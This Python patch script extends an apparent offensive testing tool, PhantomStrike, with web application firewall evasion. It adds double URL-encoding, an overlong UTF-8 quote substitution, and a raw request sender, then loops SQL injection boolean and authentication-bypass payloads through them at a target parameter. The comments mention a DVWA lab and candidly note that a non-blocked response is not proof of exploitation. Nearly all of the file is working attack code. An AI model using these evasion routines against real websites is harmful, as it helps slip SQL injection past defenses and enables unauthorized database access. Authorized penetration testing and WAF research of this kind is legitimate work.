#!/usr/bin/env python3
"""
Patch: add double URL-encoding + overlong UTF-8 evasion techniques to
waf_evasion.py (Phase 4.5, round 3). Both require sending the payload
RAW on the wire -- requests' params= auto-encodes '%' as '%25', which
would corrupt these techniques (they rely on literal, unescaped '%XX'
sequences reaching the server). _send_raw() builds the query string by
hand instead of going through requests' encoding, same reasoning as
_send_hpp() needing its own path in round 2.

CAVEAT documented in the code and in the result, not hidden: double
URL-encoding only becomes a real working bypass if the backend app
ALSO decodes twice. DVWA/PHP's $_GET only decodes once by default, so
a "landed" (non-403) result here shows the WAF didn't catch the
encoded form, but does NOT by itself prove full exploitability -- that
would need the app response to show real SQL-level evidence, not just
a non-403 status.

Run from PhantomStrike project root:
    python3 patch_add_encoding_evasion.py
"""

path = "phantomstrike/vuln/waf_evasion.py"

with open(path, "r") as f:
    content = f.read()

# --- Patch 1: add double_url_encode(), overlong_utf8_quote(), and
#     build_raw_encoded_variants() -----------------------------------------

old_1 = '''def build_advanced_variants(payload: str) -> list:'''

new_1 = '''def double_url_encode(payload: str) -> str:
    """
    Percent-encodes the payload TWICE, so the raw bytes on the wire
    look like %2527 for a single quote instead of %27. Exploits a
    potential decode-order mismatch: if the WAF inspects the request
    after only ONE decode pass, this payload is invisible to it at
    inspection time. Only becomes a real exploit if the backend app
    ALSO decodes twice (DVWA/PHP's $_GET does not, by default) --
    a "landed" result here is a WAF-layer finding, not automatically
    a confirmed full bypass. Must be sent via _send_raw(), not the
    normal requests params= path, or requests' own auto-encoding of
    '%' would corrupt the double-encoding.
    """
    once = "".join(f"%{ord(c):02X}" for c in payload)
    twice = once.replace("%", "%25")
    return twice


def overlong_utf8_quote(payload: str) -> str:
    """
    Replaces the literal single-quote (the actual injection breakout
    character in every payload here) with its invalid "overlong"
    2-byte UTF-8 encoding (%C0%A7) instead of the correct 1-byte ASCII
    form (%27). Some lenient parsers normalize this back to a real
    quote; strict UTF-8 validators reject it outright. CRS ships
    Unicode-normalization transformations specifically to catch this
    class of trick, so a block here is the EXPECTED result -- tested
    anyway to confirm this specific deployment enforces it rather than
    assuming. Also needs _send_raw() for the same reason as above.
    """
    return payload.replace("'", "%C0%A7")


def build_raw_encoded_variants(payload: str) -> list:
    """
    Techniques that must bypass requests' normal auto-encoding to work
    correctly -- kept in their own function/result bucket, tested via
    _send_raw() rather than _send(), same separation-of-concerns
    pattern as build_advanced_variants() vs build_variants().
    """
    return [
        ("double_url_encoding", double_url_encode(payload)),
        ("overlong_utf8_quote", overlong_utf8_quote(payload)),
    ]


def build_advanced_variants(payload: str) -> list:'''

assert old_1 in content, "PATCH 1 FAILED: build_advanced_variants def not found -- aborting, no changes written"
content = content.replace(old_1, new_1)

# --- Patch 2: add _send_raw() next to _send_hpp() --------------------------

old_2 = '''    def _test_one(self, source: str, technique: str, payload: str) -> dict:'''

new_2 = '''    def _send_raw(self, param_name: str, raw_encoded_value: str):
        """
        Sends raw_encoded_value for param_name WITHOUT letting requests
        auto-encode it again. Needed for double_url_encode() and
        overlong_utf8_quote() above, where the exact percent-encoded
        bytes on the wire ARE the technique -- going through requests'
        normal params= dict would re-encode any literal '%' as '%25',
        turning a deliberate '%2527' into '%252527' and breaking the
        whole point. Query string built by hand instead.
        """
        headers = {"Cookie": self.session_cookie} if self.session_cookie else None
        query = f"{param_name}={raw_encoded_value}"
        for k, v in self.extra_params.items():
            query += f"&{k}={v}"
        url = f"{self.target_url}?{query}"
        try:
            return requests.get(url, headers=headers, timeout=HTTP_REQUEST_TIMEOUT)
        except requests.exceptions.RequestException as e:
            logger.warning(f"Raw-encoded request failed for {raw_encoded_value[:50]!r}: {e}")
            return None

    def _test_one(self, source: str, technique: str, payload: str) -> dict:'''

assert old_2 in content, "PATCH 2 FAILED: _test_one def not found -- aborting, no changes written"
content = content.replace(old_2, new_2)

# --- Patch 3: wire build_raw_encoded_variants() into run() -----------------

old_3 = '''        out_path = self._save_results()
        landed = [r for r in self.results if r["outcome"] == "landed"]'''

new_3 = '''        # Round 3 -- encoding-layer techniques. Sent via _send_raw()
        # (not _send()) since these rely on exact raw wire bytes that
        # requests' normal encoding would corrupt. Technique name
        # "double_url_encoding" landing here needs the caveat carried
        # into the summary/README write-up: it shows a WAF-layer gap,
        # not automatically a confirmed full exploit (see docstring).
        for true_payload, _false_payload in SQLI_BOOLEAN_PAIRS:
            for technique, raw_value in build_raw_encoded_variants(true_payload):
                if self.rate_limit_ms > 0:
                    time.sleep(self.rate_limit_ms / 1000.0)
                resp = self._send_raw(self.param_name, raw_value)
                self._record_result("boolean_pair", technique, true_payload, resp)
        for payload in SQLI_AUTH_BYPASS_PAYLOADS:
            for technique, raw_value in build_raw_encoded_variants(payload):
                if self.rate_limit_ms > 0:
                    time.sleep(self.rate_limit_ms / 1000.0)
                resp = self._send_raw(self.param_name, raw_value)
                self._record_result("auth_bypass", technique, payload, resp)

        out_path = self._save_results()
        landed = [r for r in self.results if r["outcome"] == "landed"]'''

assert old_3 in content, "PATCH 3 FAILED: run() summary anchor not found -- aborting, no changes written"
content = content.replace(old_3, new_3)

with open(path, "w") as f:
    f.write(content)

print("Patch applied successfully to", path)
